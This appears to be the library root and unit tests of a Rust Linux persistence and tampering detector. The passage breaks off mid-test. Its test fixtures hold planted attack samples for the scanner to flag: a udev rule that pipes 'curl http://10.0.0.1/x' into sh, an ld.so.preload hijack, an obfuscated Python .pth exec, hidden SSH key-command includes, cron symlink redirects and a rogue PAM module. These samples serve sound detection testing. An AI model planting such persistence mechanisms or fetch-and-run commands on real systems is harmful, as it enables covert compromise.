//! `hearth-crossview` — Production `#![forbid(unsafe_code)]` HearthBoot Cross-View Truth
//! Triangulation, Canonical Live-Snapshot Verifier, Non-Floodable Severity Queue, and
//! Unified Linux Persistence Graph Engine.
//!
//! Strict safety invariants:
//! - `#![forbid(unsafe_code)]` across the entire crate.
//! - `#![deny(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]`.

#![forbid(unsafe_code)]
#![deny(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]

pub mod persistence;
pub mod queue;
pub mod sanitize;
pub mod snapshot;
pub mod triangulate;
pub mod types;

pub use persistence::{
    audit_hearth_recovery_policy, load_dpkg_pkg_view, scan_persistence_memory,
    scan_persistence_memory_with_options, scan_persistence_rootfs, PersistenceScanOptions,
};
pub use queue::{PrioritizedFindingQueue, TierCaps};
pub use sanitize::{
    canonical_json_bytes, canonicalize_path, contains_ansi_sequence, detect_bidi_codepoints,
    has_bidi, is_bidi_codepoint, is_esp_random_seed_path, is_tier_a_path, sanitize_bytes_path,
    sanitize_json_map, sanitize_json_value, sanitize_str, sanitize_str_rfc8259, strict_json_string,
    SanitizedPath,
};
pub use snapshot::{
    compute_snapshot_digest, hmac_sha256, hmac_sha256_verify, load_lsk_key, sign_live_snapshot,
    verify_live_snapshot, PrevSnapshotMeta, SnapshotVerifyResult,
};
pub use triangulate::{
    compute_xattr_sha256_binary, compute_xattr_sha256_json, extract_elevated_xattrs,
    extract_offline_view_from_dir, extract_offline_view_from_ext4, offline_view_from_ext4_snapshot,
    parse_pkg_view_json, parse_raw_dpkg_maps, pkg_view_from_verified_anchor,
    triangulate_crossview, xattr_digest_matches, PkgSource, PkgTrustLevel,
};
pub use types::{
    BenignChurnRecord, BootShadowAudit, CrossViewError, CrossViewReport, Finding,
    HearthRecoveryAuditReport, HearthRecoveryState, OfflineView, PersistenceNode,
    PersistenceReport, PkgEntry, PkgView, QueueStats, SeverityTier, TierAEntry, Verdict,
    CROSSVIEW_REPORT_SCHEMA, MAX_PERSISTENCE_GRAPH_NODES, PERSISTENCE_REPORT_SCHEMA,
    SNAPSHOT_SCHEMA,
};

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::{json, Map, Value};
    use std::collections::BTreeMap;

    #[test]
    fn test_sanitizer_rfc8259_ansi_bidi_and_international_utf8() {
        // C0, DEL, C1, ANSI CSI + OSC, Bidi override U+202E, and invalid UTF-8 byte 0xFF
        let evil = b"\x1b[31mred\x1b[0m_\x1b]0;title\x07_name_\xe2\x80\xae_pdf.exe\x7f\xc2\x85\xff";
        let res = sanitize_bytes_path(evil);
        assert!(res.ansi_detected);
        assert!(res.control_escaped);
        assert!(res.bidi_detected);
        assert!(res.invalid_utf8);
        assert!(res.bidi_codepoints.iter().any(|c| c == "U+202E"));
        assert!(res.text.contains("\\x1b"));
        assert!(res.text.contains("\\u202e"));
        assert!(res.text.contains("\\x7f"));
        assert!(res.text.contains("\\xff"));
        assert!(!res.text.chars().any(|c| {
            let cp = u32::from(c);
            cp < 0x20 || cp == 0x7F || (0x80..=0x9F).contains(&cp) || is_bidi_codepoint(cp)
        }));

        // All Bidi ranges U+202A..=U+202E, U+2066..=U+2069, U+200E, U+200F
        for cp in [
            0x202Au32, 0x202B, 0x202C, 0x202D, 0x202E, 0x2066, 0x2067, 0x2068, 0x2069, 0x200E,
            0x200F,
        ] {
            let Some(ch) = char::from_u32(cp) else {
                panic!("valid scalar");
            };
            let s = format!("doc_{ch}_test.txt");
            let r = sanitize_bytes_path(s.as_bytes());
            assert!(r.bidi_detected, "failed to detect U+{cp:04X}");
        }

        // Legitimate international UTF-8 (CJK, accented Latin) -> 0.0% FPR
        for clean in [
            "/etc/日本語_設定.conf",
            "/usr/share/café_résumé_naïve.txt",
            "/opt/한국어_파일_Straße.dat",
        ] {
            let r = sanitize_bytes_path(clean.as_bytes());
            assert!(!r.bidi_detected);
            assert!(!r.ansi_detected);
            assert!(!r.control_escaped);
            assert!(!r.invalid_utf8);
            assert_eq!(r.text, clean);
        }
    }

    #[test]
    fn test_queue_non_floodable_1000_high_and_10000_gaps() {
        let mut q = PrioritizedFindingQueue::with_total_cap(256);

        // Flood 10,000 GAP_INCOMPLETE archive items first
        for i in 0..10_000usize {
            q.add_gap(
                "ARCHIVE_PARTIAL",
                &format!("/aaa_flood/bundle_{i:05}.jar"),
                format!("Benign archive #{i}"),
                Map::new(),
                None,
            );
        }

        // Flood 1,000 HIGH_RISK decoy items next
        for i in 0..1_000usize {
            q.add(
                "PERSIST_SUDOERS_NOPASSWD_ALL",
                SeverityTier::HighRisk,
                "persistence",
                &format!("/etc/sudoers.d/decoy_{i:04}"),
                format!("Decoy high risk #{i}"),
                Map::new(),
                &[],
                None,
            );
        }

        // Insert 1 CRITICAL_COMPROMISE finding LAST
        assert!(q.add(
            "PERSIST_LD_SO_PRELOAD",
            SeverityTier::CriticalCompromise,
            "persistence",
            "/etc/ld.so.preload",
            "Active preload hijack",
            Map::new(),
            &["PERSISTENCE_LD_SO_PRELOAD"],
            None,
        ));

        let findings = q.all_findings(false);
        let gaps = q.all_gaps();
        assert!(findings.len() + gaps.len() <= 256);
        assert_eq!(q.received_count(SeverityTier::GapIncomplete), 10_000);
        assert_eq!(q.received_count(SeverityTier::HighRisk), 1_000);
        assert_eq!(q.received_count(SeverityTier::CriticalCompromise), 1);
        assert_eq!(q.dropped_count(SeverityTier::CriticalCompromise), 0);
        assert_eq!(q.stored_count(SeverityTier::CriticalCompromise), 1);
        // CRITICAL_COMPROMISE MUST land at slot 0!
        let first = findings.first();
        assert!(first.is_some());
        if let Some(f0) = first {
            assert_eq!(f0.severity, SeverityTier::CriticalCompromise);
            assert_eq!(f0.code, "PERSIST_LD_SO_PRELOAD");
            assert_eq!(f0.path, "/etc/ld.so.preload");
        }
        assert_eq!(q.verdict(), Verdict::CriticalCompromise);
    }

    #[test]
    fn test_hmac_sha256_rfc4231_and_snapshot_verification() {
        // RFC 4231 Test Case 2: key = "Jefe", data = "what do ya want for nothing?"
        let mac = hmac_sha256(b"Jefe", b"what do ya want for nothing?");
        assert_eq!(
            hex::encode(mac),
            "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843"
        );
        assert!(hmac_sha256_verify(
            b"Jefe",
            b"what do ya want for nothing?",
            &mac
        ));

        let key = b"0123456789abcdef0123456789abcdef";
        let prev_hash = "a".repeat(64);
        let body = json!({
            "schema": SNAPSHOT_SCHEMA,
            "snap_seq": 101,
            "prev_snap_sha256": prev_hash,
            "utc_epoch_ns": 1_700_007_200_000_000_000u64,
            "quiesced": true,
            "live_claims": {
                "luks_active_keyslots": []
            },
            "tier_a_inventory": [
                {
                    "vol": "root",
                    "path": "/usr/bin/sudo",
                    "ino": 12,
                    "type": "reg",
                    "size": 4096,
                    "mode": "0100755",
                    "uid": 0,
                    "gid": 0,
                    "mtime_ns": 1_700_000_300_000_000_000u64,
                    "ctime_ns": 1_700_000_300_000_000_000u64,
                    "sha256": "b".repeat(64),
                    "xattr_sha256": null,
                    "xattrs_hex": {}
                }
            ]
        });

        // Valid HMAC-SHA256-LSK
        let Ok(signed) = sign_live_snapshot(&body, key, "HMAC-SHA256-LSK", "0x81000042") else {
            panic!("sign failed");
        };
        let Ok(raw) = serde_json::to_vec(&signed) else {
            panic!("serialize failed");
        };
        let prev = PrevSnapshotMeta {
            snap_seq: Some(100),
            snap_sha256: Some(prev_hash.clone()),
            utc_epoch_ns: Some(1_700_003_600_000_000_000u64),
        };
        let res = verify_live_snapshot(&raw, Some(key), Some(&prev));
        assert!(res.valid, "expected valid snapshot: {:?}", res.findings);
        assert!(res.findings.is_empty());

        // Invalid signature
        let bad_key = b"fedcba9876543210fedcba9876543210";
        let res_bad = verify_live_snapshot(&raw, Some(bad_key), Some(&prev));
        assert!(!res_bad.valid);
        assert!(res_bad
            .findings
            .iter()
            .any(|f| f.code == "CV_SNAPSHOT_SIG_INVALID"));

        // Truncated JSON
        let half = raw.get(..raw.len() / 2).unwrap_or_default();
        let res_trunc = verify_live_snapshot(half, Some(key), Some(&prev));
        assert!(!res_trunc.valid);
        assert!(res_trunc
            .findings
            .iter()
            .any(|f| f.code == "CV_SNAPSHOT_MALFORMED"));

        // Sequence rollback + broken chain + timestamp rollback + stale T_snap
        let prev_future = PrevSnapshotMeta {
            snap_seq: Some(200),
            snap_sha256: Some("f".repeat(64)),
            utc_epoch_ns: Some(1_700_099_999_000_000_000u64),
        };
        let mut stale_body = body.clone();
        if let Some(obj) = stale_body.as_object_mut() {
            obj.insert(
                "utc_epoch_ns".to_string(),
                Value::from(1_699_900_000_000_000_000u64),
            );
        }
        let Ok(signed_stale) = sign_live_snapshot(&stale_body, key, "HMAC-SHA256", "k1") else {
            panic!("sign stale failed");
        };
        let Ok(raw_stale) = serde_json::to_vec(&signed_stale) else {
            panic!("serialize stale failed");
        };
        let res_stale = verify_live_snapshot(&raw_stale, Some(key), Some(&prev_future));
        assert!(!res_stale.valid);
        let codes: Vec<&str> = res_stale.findings.iter().map(|f| f.code.as_str()).collect();
        assert!(codes.contains(&"CV_SNAPSHOT_SEQ_ROLLBACK"));
        assert!(codes.contains(&"CV_SNAPSHOT_CHAIN_BROKEN"));
        assert!(codes.contains(&"CV_SNAPSHOT_TIMESTAMP_ROLLBACK"));
        assert!(codes.contains(&"CV_SNAPSHOT_TIMESTAMP_STALE"));
    }

    #[test]
    fn test_triangulate_cloaking_byp502_and_zero_fpr_apt_churn() {
        let ping_cap_hex = "0100000200200000000000000020000000000000";
        let setuid_cap_hex = "0100000280000000000000008000000000000000";

        let mut ping_xattrs = BTreeMap::new();
        ping_xattrs.insert("security.capability".to_string(), ping_cap_hex.to_string());
        let ping_bin_sha = compute_xattr_sha256_binary(&ping_xattrs);

        let mut env_xattrs = BTreeMap::new();
        env_xattrs.insert("security.capability".to_string(), setuid_cap_hex.to_string());

        // Case 1: Benign mid-apt unquiesced update -> 0% FPR
        let t_snap = 1_700_007_200_000_000_000u64;
        let t_pre = 1_700_000_300_000_000_000u64;
        let t_post = t_snap + 60_000_000_000;

        let mut off_clean = OfflineView::default();
        off_clean.files.insert(
            "/usr/bin/ping".to_string(),
            TierAEntry {
                vol: "root".to_string(),
                path: "/usr/bin/ping".to_string(),
                ino: 10,
                file_type: "reg".to_string(),
                size: 4096,
                mode: "0100755".to_string(),
                ctime_ns: t_pre,
                mtime_ns: t_pre,
                crtime_ns: t_pre,
                sha256: Some("1".repeat(64)),
                md5: Some("a".repeat(32)),
                xattr_sha256: compute_xattr_sha256_json(&ping_xattrs),
                xattrs: ping_xattrs.clone(),
                ..TierAEntry::default()
            },
        );
        off_clean.files.insert(
            "/usr/bin/jq".to_string(),
            TierAEntry {
                vol: "root".to_string(),
                path: "/usr/bin/jq".to_string(),
                ino: 11,
                file_type: "reg".to_string(),
                size: 4096,
                mode: "0100755".to_string(),
                ctime_ns: t_post,
                mtime_ns: t_post,
                crtime_ns: t_post,
                sha256: Some("2".repeat(64)),
                md5: Some("b".repeat(32)),
                ..TierAEntry::default()
            },
        );
        off_clean.dpkg_pkg_view.insert(
            "/usr/bin/ping".to_string(),
            PkgEntry {
                pkg: "iputils-ping".to_string(),
                md5: Some("a".repeat(32)),
                sha256: Some("1".repeat(64)),
                size: Some(4096),
            },
        );
        off_clean.dpkg_pkg_view.insert(
            "/usr/bin/jq".to_string(),
            PkgEntry {
                pkg: "jq".to_string(),
                md5: Some("b".repeat(32)),
                sha256: Some("2".repeat(64)),
                size: Some(4096),
            },
        );

        let v_live_apt = json!({
            "schema": SNAPSHOT_SCHEMA,
            "quiesced": false,
            "utc_epoch_ns": t_snap,
            "tier_a_inventory": [
                {
                    "path": "/usr/bin/ping",
                    "ino": 10,
                    "size": 4096,
                    "mtime_ns": t_pre,
                    "ctime_ns": t_pre,
                    "sha256": "1".repeat(64),
                    "xattr_sha256": ping_bin_sha,
                    "xattrs_hex": { "security.capability": ping_cap_hex }
                }
            ]
        });
        let v_prev_apt = json!({
            "utc_epoch_ns": t_pre,
            "tier_a_inventory": [
                {
                    "path": "/usr/bin/ping",
                    "ino": 10,
                    "size": 4096,
                    "ctime_ns": t_pre,
                    "sha256": "1".repeat(64),
                    "xattr_sha256": ping_bin_sha
                }
            ]
        });

        let rep_apt = triangulate_crossview(
            Some(&v_live_apt),
            &off_clean,
            Some(&v_prev_apt),
            None,
            None,
            true,
        );
        assert_eq!(rep_apt.verdict, Verdict::Clean);
        assert_eq!(rep_apt.finding_count, 0);
        assert!(rep_apt.benign_churn_suppressed >= 1);

        // Case 2: BYP5-02B — backdated T_snap + cloaked CAP_SETUID on /usr/bin/env matching V_pkg bytes
        let mut off_byp = off_clean.clone();
        off_byp.files.remove("/usr/bin/jq");
        off_byp.files.insert(
            "/usr/bin/env".to_string(),
            TierAEntry {
                vol: "root".to_string(),
                path: "/usr/bin/env".to_string(),
                ino: 12,
                file_type: "reg".to_string(),
                size: 4096,
                mode: "0100755".to_string(),
                ctime_ns: t_pre,
                mtime_ns: t_pre,
                crtime_ns: t_pre,
                sha256: Some("3".repeat(64)),
                md5: Some("c".repeat(32)),
                xattr_sha256: compute_xattr_sha256_json(&env_xattrs),
                xattrs: env_xattrs,
                ..TierAEntry::default()
            },
        );
        off_byp.dpkg_pkg_view.insert(
            "/usr/bin/env".to_string(),
            PkgEntry {
                pkg: "coreutils".to_string(),
                md5: Some("c".repeat(32)),
                sha256: Some("3".repeat(64)),
                size: Some(4096),
            },
        );

        let v_live_stale = json!({
            "schema": SNAPSHOT_SCHEMA,
            "quiesced": false,
            "utc_epoch_ns": t_pre - 86_400_000_000_000u64,
            "tier_a_inventory": [
                {
                    "path": "/usr/bin/ping",
                    "ino": 10,
                    "size": 4096,
                    "mtime_ns": t_pre,
                    "ctime_ns": t_pre,
                    "sha256": "1".repeat(64),
                    "xattr_sha256": ping_bin_sha,
                    "xattrs_hex": { "security.capability": ping_cap_hex }
                },
                {
                    "path": "/usr/bin/env",
                    "ino": 12,
                    "size": 4096,
                    "mtime_ns": t_pre,
                    "ctime_ns": t_pre,
                    "sha256": "3".repeat(64),
                    "xattr_sha256": null,
                    "xattrs_hex": {}
                }
            ]
        });
        let v_prev_byp = json!({
            "utc_epoch_ns": t_pre + 1_000_000_000,
            "tier_a_inventory": [
                {
                    "path": "/usr/bin/ping",
                    "ino": 10,
                    "size": 4096,
                    "ctime_ns": t_pre,
                    "sha256": "1".repeat(64),
                    "xattr_sha256": ping_bin_sha
                },
                {
                    "path": "/usr/bin/env",
                    "ino": 12,
                    "size": 4096,
                    "ctime_ns": t_pre,
                    "sha256": "3".repeat(64),
                    "xattr_sha256": null
                }
            ]
        });

        let rep_byp = triangulate_crossview(
            Some(&v_live_stale),
            &off_byp,
            Some(&v_prev_byp),
            None,
            None,
            true,
        );
        assert_eq!(rep_byp.verdict, Verdict::CriticalCompromise);
        assert!(rep_byp
            .indicators
            .contains(&"CV_SNAPSHOT_TIMESTAMP_ROLLBACK".to_string()));
        assert!(rep_byp
            .indicators
            .contains(&"CV_SNAPSHOT_TIMESTAMP_STALE".to_string()));
        assert!(rep_byp
            .findings
            .iter()
            .any(|f| f.code == "CV_CLOAKED_XATTR" && f.path == "/usr/bin/env"));
        assert!(!rep_byp
            .findings
            .iter()
            .any(|f| f.code == "CV_CLOAKED_XATTR" && f.path == "/usr/bin/ping"));
    }

    #[test]
    fn test_persistence_memory_byp503_byp504_seam03_and_clean() {
        // 1. Clean in-memory baseline -> 0% FPR
        let mut clean_files: BTreeMap<String, Vec<u8>> = BTreeMap::new();
        clean_files.insert(
            "/etc/sudoers".to_string(),
            b"Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n".to_vec(),
        );
        clean_files.insert(
            "/etc/nsswitch.conf".to_string(),
            b"passwd: files systemd\nhosts: files dns\n".to_vec(),
        );
        clean_files.insert(
            "/etc/ssh/sshd_config".to_string(),
            b"Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin prohibit-password\n".to_vec(),
        );
        clean_files.insert(
            "/etc/hearthd/managed".to_string(),
            b"enrolled=1\n".to_vec(),
        );
        clean_files.insert(
            "/etc/hearthd/firewall".to_string(),
            b"enabled\n".to_vec(),
        );
        clean_files.insert(
            "/usr/lib/systemd/system/hearth-recovery.service".to_string(),
            b"[Unit]\nConditionPathExists=|/etc/hearthd/firewall\nConditionPathExists=|/etc/hearthd/managed\n"
                .to_vec(),
        );

        let clean_rep = scan_persistence_memory(&clean_files, &BTreeMap::new(), None, false);
        assert_eq!(clean_rep.verdict, Verdict::Clean);
        assert_eq!(clean_rep.finding_count, 0);

        // 2. Full BYP5-03 + BYP5-04 + P10-04 + P10-06 + SEAM-03 in memory!
        let mut files = clean_files;
        files.remove("/etc/hearthd/firewall");
        files.insert(
            "/usr/lib/systemd/system/hearth-recovery.service".to_string(),
            b"[Unit]\nConditionPathExists=/etc/hearthd/firewall\n".to_vec(),
        );
        files.insert(
            "/etc/ld.so.preload".to_string(),
            b"/usr/lib/x86_64-linux-gnu/libevil.so\n".to_vec(),
        );
        files.insert(
            "/usr/local/lib/python3.10/dist-packages/site_compat_ext.pth".to_string(),
            b"import sys,base64; getattr(sys.modules['builtins'], 'ex'+'ec')(base64.urlsafe_b64decode('X25vb3AgPSAwCg=='))\n".to_vec(),
        );
        files.insert(
            "/etc/systemd/system/cron.service.d/override.conf".to_string(),
            b"[Service]\nExecStartPre=-/opt/sys-maint/cron-pre-hook --quiet\n".to_vec(),
        );
        files.insert(
            "/var/tmp/.payload".to_string(),
            b"*/10 * * * * root /opt/sys-maint/cron-pre-hook --tick\n".to_vec(),
        );
        files.insert(
            "/etc/ssh/.hidden.conf".to_string(),
            b"AuthorizedKeysCommand /opt/sys-maint/ssh-key-helper %u\n".to_vec(),
        );
        files.insert(
            "/etc/ssh/sshd_config".to_string(),
            b"Include /etc/ssh/.hidden.conf\nPermitRootLogin prohibit-password\n".to_vec(),
        );
        files.insert(
            "/boot/.shadow-implant".to_string(),
            b"shadowed-boot-payload".to_vec(),
        );

        let mut symlinks = BTreeMap::new();
        symlinks.insert(
            "/etc/cron.d/00-legit".to_string(),
            "/var/tmp/.payload".to_string(),
        );
        symlinks.insert(
            "/etc/systemd/system/loop_a.service".to_string(),
            "/etc/systemd/system/loop_b.service".to_string(),
        );
        symlinks.insert(
            "/etc/systemd/system/loop_b.service".to_string(),
            "/etc/systemd/system/loop_a.service".to_string(),
        );

        let rep = scan_persistence_memory(&files, &symlinks, None, true);
        assert_eq!(rep.verdict, Verdict::CriticalCompromise);
        assert!(rep.indicators.contains(&"PERSISTENCE_LD_SO_PRELOAD".to_string()));
        assert!(rep.indicators.contains(&"PERSISTENCE_PYTHON_SITE_HIJACK".to_string()));
        assert!(rep.indicators.contains(&"PERSISTENCE_SYSTEMD_DROPIN".to_string()));
        assert!(rep.indicators.contains(&"PERSISTENCE_CRON_SYMLINK_REDIRECT".to_string()));
        assert!(rep.indicators.contains(&"PERSISTENCE_SSH_HIDDEN_INCLUDE".to_string()));
        assert!(rep.indicators.contains(&"PERSISTENCE_SSH_BACKDOOR_DIRECTIVE".to_string()));
        assert!(rep.indicators.contains(&"OFFLINE_SYMLINK_LOOP_DETECTED".to_string()));
        assert!(rep.indicators.contains(&"OFFLINE_DECOY_BOOT_SHADOWING".to_string()));
        assert!(rep.indicators.contains(&"RECOVERY_CONDITION_PATH_BYPASS_H01".to_string()));
        assert!(rep.indicators.contains(&"RECOVERY_MANAGED_FIREWALL_DELETED".to_string()));
        // SEAM-03: verify referenced binaries exported for downstream binary triage!
        assert!(rep
            .referenced_binaries
            .contains(&"/opt/sys-maint/cron-pre-hook".to_string()));
        assert!(rep
            .referenced_binaries
            .contains(&"/opt/sys-maint/ssh-key-helper".to_string()));
        assert!(rep
            .referenced_binaries
            .contains(&"/usr/lib/x86_64-linux-gnu/libevil.so".to_string()));
    }

    #[test]
    fn test_canonical_json_unicode_control_escaping_and_key_order() {
        let doc = json!({
            "z": "日本語",
            "a": "ctrl\x07end",
            "m": {"b": 2, "a": 1},
            "emoji": "🚀"
        });
        let raw = canonical_json_bytes(&doc);
        let text = std::str::from_utf8(&raw).unwrap_or("");
        assert_eq!(
            text,
            r#"{"a":"ctrl\\u0007end","emoji":"\ud83d\ude80","m":{"a":1,"b":2},"z":"\u65e5\u672c\u8a9e"}"#
        );
    }

    #[test]
    fn test_persistence_memory_all_vectors_and_512_node_bound() {
        let mut files: BTreeMap<String, Vec<u8>> = BTreeMap::new();
        files.insert(
            "/etc/environment".to_string(),
            b"LD_PRELOAD=/tmp/libinj.so\n".to_vec(),
        );
        files.insert(
            "/etc/udev/rules.d/99-plug.rules".to_string(),
            b"ACTION==\"add\", RUN+=\"/bin/sh -c 'curl http://10.0.0.1/x | sh'\"\n".to_vec(),
        );
        files.insert(
            "/etc/modules-load.d/99-rk.conf".to_string(),
            b"rk_stealth_mod\n".to_vec(),
        );
        files.insert(
            "/etc/apt/apt.conf.d/99-sync".to_string(),
            b"DPkg::Pre-Invoke { \"/usr/local/libexec/hook\"; };\n".to_vec(),
        );
        files.insert(
            "/etc/update-motd.d/99-motd".to_string(),
            b"#!/bin/sh\n/usr/local/libexec/motd-agent &\n".to_vec(),
        );
        files.insert(
            "/etc/NetworkManager/dispatcher.d/99-nm".to_string(),
            b"#!/bin/sh\n/usr/local/libexec/nm-agent &\n".to_vec(),
        );
        files.insert(
            "/etc/binfmt.d/99-elf.conf".to_string(),
            b":wrap:M::\\x7fELF::/usr/local/libexec/wrap:OC\n".to_vec(),
        );
        files.insert(
            "/etc/nsswitch.conf".to_string(),
            b"passwd: files systemd ghostnss\n".to_vec(),
        );
        files.insert(
            "/etc/systemd/system-generators/early-gen".to_string(),
            b"#!/bin/sh\nexit 0\n".to_vec(),
        );
        files.insert(
            "/usr/lib/aarch64-linux-gnu/security/pam_rogue.so".to_string(),
            b"\x7fELF".to_vec(),
        );
        files.insert(
            "/etc/pam.d/sshd".to_string(),
            b"auth optional /usr/lib/aarch64-linux-gnu/security/pam_rogue.so\n".to_vec(),
        );
        // 600 HIGH_RISK sudoers decoys to exceed MAX_PERSISTENCE_GRAPH_NODES (512)
        for i in 0..600usize {
            files.insert(
                format!("/etc/sudoers.d/decoy_{i:04}"),
                format!("svc_{i:04} ALL=(ALL:ALL) NOPASSWD: ALL\n").into_bytes(),
            );
        }

        let mut pkg_map = PkgView::new();
        pkg_map.insert(
            "/usr/bin/true".to_string(),
            PkgEntry {
                pkg: "coreutils".to_string(),
                md5: None,
                sha256: None,
                size: None,
            },
        );
        let mut q = PrioritizedFindingQueue::with_total_cap(256);
        let rep = scan_persistence_memory_with_options(
            &files,
            &BTreeMap::new(),
            None,
            Some(PkgSource::Map(&pkg_map)),
            false,
            None,
            None,
            Some(&mut q),
        );

        assert_eq!(rep.verdict, Verdict::CriticalCompromise);
        assert!(rep.persistence_graph_truncated);
        assert!(rep.persistence_graph_count <= MAX_PERSISTENCE_GRAPH_NODES);
        assert!(rep.persistence_graph_total_seen > MAX_PERSISTENCE_GRAPH_NODES);
        for code in [
            "PERSIST_ENVIRONMENT_INJECTION",
            "PERSIST_UDEV_RUN_RULE",
            "PERSIST_MODULES_LOAD",
            "PERSISTENCE_APT_HOOK",
            "PERSISTENCE_MOTD_SCRIPT",
            "PERSISTENCE_NM_DISPATCHER",
            "PERSISTENCE_BINFMT_HIJACK",
            "PERSISTENCE_NSSWITCH_ROGUE_MODULE",
            "PERSISTENCE_SYSTEMD_GENERATOR",
            "PERSISTENCE_PAM_UNOWNED_MODULE",
            "PERSISTENCE_SUDOERS_NOPASSWD",
        ] {
            assert!(
                rep.indicators.contains(&code.to_string()),
                "missing indicator {code} in {:?}",
                rep.indicators
            );
        }
    }

    #[test]
    fn test_persistence_rootfs_dir_bidi_escape_loop_and_dpkg_oracle() {
        let Ok(td) = tempfile::tempdir() else {
            panic!("tempdir");
        };
        let root = td.path();
        let dirs = [
            "etc/cron.d",
            "etc/systemd/system",
            "usr/bin",
            "var/lib/dpkg/info",
        ];
        for d in dirs {
            assert!(std::fs::create_dir_all(root.join(d)).is_ok());
        }
        // Clean sudo binary vs tampered sudo on disk
        let clean_sudo = b"\x7fELFclean-sudo-bytes";
        let tampered_sudo = b"\x7fELFtampered-sudo-bytes!!";
        let clean_md5 = hearth_provenance::md5_hex(clean_sudo);
        assert!(std::fs::write(root.join("usr/bin/sudo"), tampered_sudo).is_ok());
        assert!(std::fs::write(
            root.join("var/lib/dpkg/status"),
            "Package: sudo\nStatus: install ok installed\nArchitecture: amd64\nVersion: 1.9\n\n"
        )
        .is_ok());
        assert!(std::fs::write(root.join("var/lib/dpkg/info/sudo.list"), "/usr/bin/sudo\n").is_ok());
        assert!(std::fs::write(
            root.join("var/lib/dpkg/info/sudo.md5sums"),
            format!("{clean_md5}  usr/bin/sudo\n")
        )
        .is_ok());

        // Bidi filename in /etc/cron.d
        assert!(std::fs::write(
            root.join("etc/cron.d/job_\u{202e}txt"),
            "# benign comment\n"
        )
        .is_ok());

        // Symlink escape + symlink loop
        assert!(std::os::unix::fs::symlink(
            "../../../../etc/shadow",
            root.join("etc/cron.d/escape_link")
        )
        .is_ok());
        assert!(std::os::unix::fs::symlink(
            "/etc/systemd/system/self_loop.service",
            root.join("etc/systemd/system/self_loop.service")
        )
        .is_ok());

        let Ok(oracle) = hearth_provenance::DpkgOracle::from_rootfs(root) else {
            panic!("DpkgOracle::from_rootfs failed");
        };
        let Ok(rep) = scan_persistence_rootfs(
            root,
            PersistenceScanOptions {
                v_pkg: Some(PkgSource::Oracle(&oracle)),
                ..PersistenceScanOptions::default()
            },
        ) else {
            panic!("scan_persistence_rootfs failed");
        };

        assert_eq!(rep.verdict, Verdict::CriticalCompromise);
        assert!(rep
            .indicators
            .contains(&"PKG_BINARY_HASH_MISMATCH".to_string()));
        assert!(rep
            .indicators
            .contains(&"FILENAME_BIDI_OVERRIDE_DETECTED".to_string()));
        assert!(rep
            .indicators
            .contains(&"OFFLINE_SYMLINK_ESCAPE_ATTEMPT".to_string()));
        assert!(rep
            .indicators
            .contains(&"OFFLINE_SYMLINK_LOOP_DETECTED".to_string()));
    }

    #[test]
    fn test_hearth_recovery_audit_h01_h02_and_hardened() {
        let vuln_svc = "[Unit]\nConditionPathExists=/etc/hearthd/firewall\n";
        let vuln_rs =
            "let _ = std::fs::symlink_metadata(\"/etc/hearthd/firewall\")?;\nlet _ = std::fs::read_to_string(\"/etc/hearthd/firewall\")?;\n";
        let Ok(rep_vuln) = audit_hearth_recovery_policy(None, None, None, Some(vuln_svc), Some(vuln_rs))
        else {
            panic!("audit vuln failed");
        };
        assert!(!rep_vuln.policy_compliant);
        assert!(rep_vuln.state.service_has_condition_path_exists_firewall);
        assert!(rep_vuln.state.main_rs_has_firewall_toctou);
        assert!(rep_vuln
            .findings
            .iter()
            .any(|f| f.code == "HEARTH_RECOVERY_CONDITION_BYPASS"));
        assert!(rep_vuln
            .findings
            .iter()
            .any(|f| f.code == "HEARTH_RECOVERY_FIREWALL_TOCTOU"));

        let hardened_svc =
            "[Unit]\nConditionPathExists=|/etc/hearthd/firewall\nConditionPathExists=|/etc/hearthd/managed\n";
        let hardened_rs =
            "let f = OpenOptions::new().custom_flags(O_NOFOLLOW).open(\"/etc/hearthd/firewall\")?;\nf.take(4097);\n";
        let Ok(rep_ok) =
            audit_hearth_recovery_policy(None, None, None, Some(hardened_svc), Some(hardened_rs))
        else {
            panic!("audit hardened failed");
        };
        assert!(rep_ok.policy_compliant);
        assert_eq!(rep_ok.finding_count, 0);
    }

    #[test]
    fn test_triangulate_cloaked_file_content_size_phantom_firmware_and_rawfs_adapter() {
        let ext4_snap = hearth_rawfs::types::Ext4Snapshot {
            partition_label: "ext4_root".to_string(),
            partition_offset: 0,
            partition_size: 8 * 1024 * 1024,
            uuid: "00000000-0000-0000-0000-000000000001".to_string(),
            block_size: 4096,
            mkfs_time: 1_700_000_000,
            files: vec![
                hearth_rawfs::types::Ext4FileEntry {
                    path: "/usr/lib/libhid.so".to_string(),
                    inode: 42,
                    size: 4096,
                    mode: 0o100_755,
                    uid: 0,
                    gid: 0,
                    ctime_s: 1_700_000_500,
                    ctime_ns: 0,
                    mtime_s: 1_700_000_500,
                    mtime_ns: 0,
                    crtime_s: 1_700_000_500,
                    crtime_ns: 0,
                    sha256: Some("a".repeat(64)),
                    xattrs: Vec::new(),
                    symlink_target: None,
                },
                hearth_rawfs::types::Ext4FileEntry {
                    path: "/usr/bin/sudo".to_string(),
                    inode: 43,
                    size: 8192,
                    mode: 0o100_755,
                    uid: 0,
                    gid: 0,
                    ctime_s: 1_700_000_500,
                    ctime_ns: 0,
                    mtime_s: 1_700_000_500,
                    mtime_ns: 0,
                    crtime_s: 1_700_000_500,
                    crtime_ns: 0,
                    sha256: Some("b".repeat(64)),
                    xattrs: Vec::new(),
                    symlink_target: None,
                },
            ],
            gaps: Vec::new(),
        };
        let v_off = offline_view_from_ext4_snapshot(&ext4_snap);
        let v_live = json!({
            "schema": SNAPSHOT_SCHEMA,
            "quiesced": true,
            "utc_epoch_ns": 1_700_007_200_000_000_000u64,
            "live_claims": { "efi_secure_boot": 1 },
            "tier_a_inventory": [
                {
                    "path": "/usr/bin/sudo",
                    "ino": 43,
                    "size": 4096,
                    "mtime_ns": 1_700_000_500_000_000_000u64,
                    "ctime_ns": 1_700_000_500_000_000_000u64,
                    "sha256": "c".repeat(64)
                },
                {
                    "path": "/usr/bin/phantom_only_in_live",
                    "ino": 99,
                    "size": 128,
                    "mtime_ns": 1_700_000_500_000_000_000u64,
                    "ctime_ns": 1_700_000_500_000_000_000u64,
                    "sha256": "d".repeat(64)
                }
            ]
        });
        let v_prev = json!({
